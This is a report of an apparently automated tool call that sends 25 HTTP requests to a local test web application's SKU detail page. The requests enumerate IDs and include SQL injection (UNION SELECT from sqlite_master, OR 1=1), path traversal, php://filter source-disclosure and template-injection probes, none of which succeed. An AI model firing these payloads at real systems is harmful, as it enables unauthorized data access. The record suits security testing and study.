# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-6
- **Identifier**: sku_product_detail_idor_sqli_b
- **Call ID**: 3JWcb5qXgHLTrxEmHGugBs6CJXu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8081
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /sku_product_detail.php?id=1
    /sku_product_detail.php?id=2
    /sku_product_detail.php?id=3
    /sku_product_detail.php?id=4
    /sku_product_detail.php?id=5
    /sku_product_detail.php?id=6
    /sku_product_detail.php?id=7
    /sku_product_detail.php?id=8
    /sku_product_detail.php?id=9
    /sku_product_detail.php?id=10
    /sku_product_detail.php?id=15
    /sku_product_detail.php?id=20
    /sku_product_detail.php?id=1%27
    /sku_product_detail.php?id=1%20OR%201=1
    /sku_product_detail.php?id=1%20AND%201=2
    /sku_product_detail.php?id=-1%20UNION%20SELECT%201,2,3,4
    /sku_product_detail.php?id=1%27%20AND%20%271%27=%271
    /sku_product_detail.php?id=../
    /sku_product_detail.php?id=php://filter/convert.base64-encode/resource=sku_product_detail.php
    /sku_product_detail.php?id=0
    /sku_product_detail.php?id=-1
    /sku_product_detail.php?id=1%20UNION%20SELECT%201,2
    /sku_product_detail.php?id=1%20UNION%20SELECT%201,2,3
    /sku_product_detail.php?id=1%20UNION%20SELECT%20sql,2,3,4%20FROM%20sqlite_master
    /sku_product_detail.php?id=1%27%20OR%20%271%27=%271
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 25
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [7/25] /sku_product_detail.php?id=7 -> Status: 200, Size: 198 bytes
[info] [1/25] /sku_product_detail.php?id=1 -> Status: 200, Size: 355 bytes
[info] [4/25] /sku_product_detail.php?id=4 -> Status: 200, Size: 198 bytes
[info] [2/25] /sku_product_detail.php?id=2 -> Status: 200, Size: 348 bytes
[info] [3/25] /sku_product_detail.php?id=3 -> Status: 200, Size: 198 bytes
[info] [8/25] /sku_product_detail.php?id=8 -> Status: 200, Size: 198 bytes
[info] [6/25] /sku_product_detail.php?id=6 -> Status: 200, Size: 198 bytes
[info] [5/25] /sku_product_detail.php?id=5 -> Status: 200, Size: 198 bytes
[info] [9/25] /sku_product_detail.php?id=9 -> Status: 200, Size: 198 bytes
[info] [10/25] /sku_product_detail.php?id=10 -> Status: 200, Size: 198 bytes
[info] [11/25] /sku_product_detail.php?id=15 -> Status: 200, Size: 198 bytes
[info] [12/25] /sku_product_detail.php?id=20 -> Status: 200, Size: 198 bytes
[info] [14/25] /sku_product_detail.php?id=1%20OR%201=1 -> Status: 200, Size: 198 bytes
[info] [15/25] /sku_product_detail.php?id=1%20AND%201=2 -> Status: 200, Size: 198 bytes
[info] [13/25] /sku_product_detail.php?id=1%27 -> Status: 200, Size: 198 bytes
[info] [16/25] /sku_product_detail.php?id=-1%20UNION%20SELECT%201,2,3,4 -> Status: 200, Size: 198 bytes
[info] [17/25] /sku_product_detail.php?id=1%27%20AND%20%271%27=%271 -> Status: 200, Size: 198 bytes
[info] [18/25] /sku_product_detail.php?id=../ -> Status: 200, Size: 198 bytes
[info] [21/25] /sku_product_detail.php?id=-1 -> Status: 200, Size: 198 bytes
[info] [19/25] /sku_product_detail.php?id=php://filter/convert.base64-encode/resource=sku_product_detail.php -> Status: 200, Size: 198 bytes
[info] [20/25] /sku_product_detail.php?id=0 -> Status: 200, Size: 198 bytes
[info] [22/25] /sku_product_detail.php?id=1%20UNION%20SELECT%201,2 -> Status: 200, Size: 198 bytes
[info] [23/25] /sku_product_detail.php?id=1%20UNION%20SELECT%201,2,3 -> Status: 200, Size: 198 bytes
[info] [24/25] /sku_product_detail.php?id=1%20UNION%20SELECT%20sql,2,3,4%20FROM%20sqlite_master -> Status: 200, Size: 198 bytes
[info] [25/25] /sku_product_detail.php?id=1%27%20OR%20%271%27=%271 -> Status: 200, Size: 198 bytes
[info] === Batch Request Summary ===
[info] Total: 25, Success: 25, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2306655596.txt
[info] === Batch HTTP Request Results ===
Total Requests: 25
Successful: 25
Filtered: 0
Errors: 0

--- Request #7 ---
Path: /sku_product_detail.php?id=7
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #1 ---
Path: /sku_product_detail.php?id=1
Status: 200
Size: 355 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 355

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p><strong>ID:</strong> 1</p>
        <p><strong>SKU:</strong> TESTINJECT1</p>
        <p><strong>Name:</strong> injecttest</p>
        <p><strong>Description:</strong> probe</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #4 ---
Path: /sku_product_detail.php?id=4
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #2 ---
Path: /sku_product_detail.php?id=2
Status: 200
Size: 348 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 348

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p><strong>ID:</strong> 2</p>
        <p><strong>SKU:</strong> TWIGTEST</p>
        <p><strong>Name:</strong> test</p>
        <p><strong>Description:</strong> {{7*7}}</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #3 ---
Path: /sku_product_detail.php?id=3
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #8 ---
Path: /sku_product_detail.php?id=8
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #6 ---
Path: /sku_product_detail.php?id=6
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #5 ---
Path: /sku_product_detail.php?id=5
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #9 ---
Path: /sku_product_detail.php?id=9
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #10 ---
Path: /sku_product_detail.php?id=10
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #11 ---
Path: /sku_product_detail.php?id=15
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #12 ---
Path: /sku_product_detail.php?id=20
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #14 ---
Path: /sku_product_detail.php?id=1%20OR%201=1
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #15 ---
Path: /sku_product_detail.php?id=1%20AND%201=2
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #13 ---
Path: /sku_product_detail.php?id=1%27
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #16 ---
Path: /sku_product_detail.php?id=-1%20UNION%20SELECT%201,2,3,4
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #17 ---
Path: /sku_product_detail.php?id=1%27%20AND%20%271%27=%271
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #18 ---
Path: /sku_product_detail.php?id=../
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #21 ---
Path: /sku_product_detail.php?id=-1
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #19 ---
Path: /sku_product_detail.php?id=php://filter/convert.base64-encode/resource=sku_product_detail.php
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #20 ---
Path: /sku_product_detail.php?id=0
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #22 ---
Path: /sku_product_detail.php?id=1%20UNION%20SELECT%201,2
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #23 ---
Path: /sku_product_detail.php?id=1%20UNION%20SELECT%201,2,3
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #24 ---
Path: /sku_product_detail.php?id=1%20UNION%20SELECT%20sql,2,3,4%20FROM%20sqlite_master
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>


--- Request #25 ---
Path: /sku_product_detail.php?id=1%27%20OR%20%271%27=%271
Status: 200
Size: 198 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:12:13 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 7      /sku_product_detail.php?id=7                       200      198       
[info] 1      /sku_product_detail.php?id=1                       200      355       
[info] 4      /sku_product_detail.php?id=4                       200      198       
[info] 2      /sku_product_detail.php?id=2                       200      348       
[info] 3      /sku_product_detail.php?id=3                       200      198       
[info] 8      /sku_product_detail.php?id=8                       200      198       
[info] 6      /sku_product_detail.php?id=6                       200      198       
[info] 5      /sku_product_detail.php?id=5                       200      198       
[info] 9      /sku_product_detail.php?id=9                       200      198       
[info] 10     /sku_product_detail.php?id=10                      200      198       
[info] 11     /sku_product_detail.php?id=15                      200      198       
[info] 12     /sku_product_detail.php?id=20                      200      198       
[info] 14     /sku_product_detail.php?id=1%20OR%201=1            200      198       
[info] 15     /sku_product_detail.php?id=1%20AND%201=2           200      198       
[info] 13     /sku_product_detail.php?id=1%27                    200      198       
[info] 16     /sku_product_detail.php?id=-1%20UNION%20SELEC...   200      198       
[info] 17     /sku_product_detail.php?id=1%27%20AND%20%271%...   200      198       
[info] 18     /sku_product_detail.php?id=../                     200      198       
[info] 21     /sku_product_detail.php?id=-1                      200      198       
[info] 19     /sku_product_detail.php?id=php://filter/conve...   200      198       
[info] 20     /sku_product_detail.php?id=0                       200      198       
[info] 22     /sku_product_detail.php?id=1%20UNION%20SELECT...   200      198       
[info] 23     /sku_product_detail.php?id=1%20UNION%20SELECT...   200      198       
[info] 24     /sku_product_detail.php?id=1%20UNION%20SELECT...   200      198       
[info] 25     /sku_product_detail.php?id=1%27%20OR%20%271%2...   200      198       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
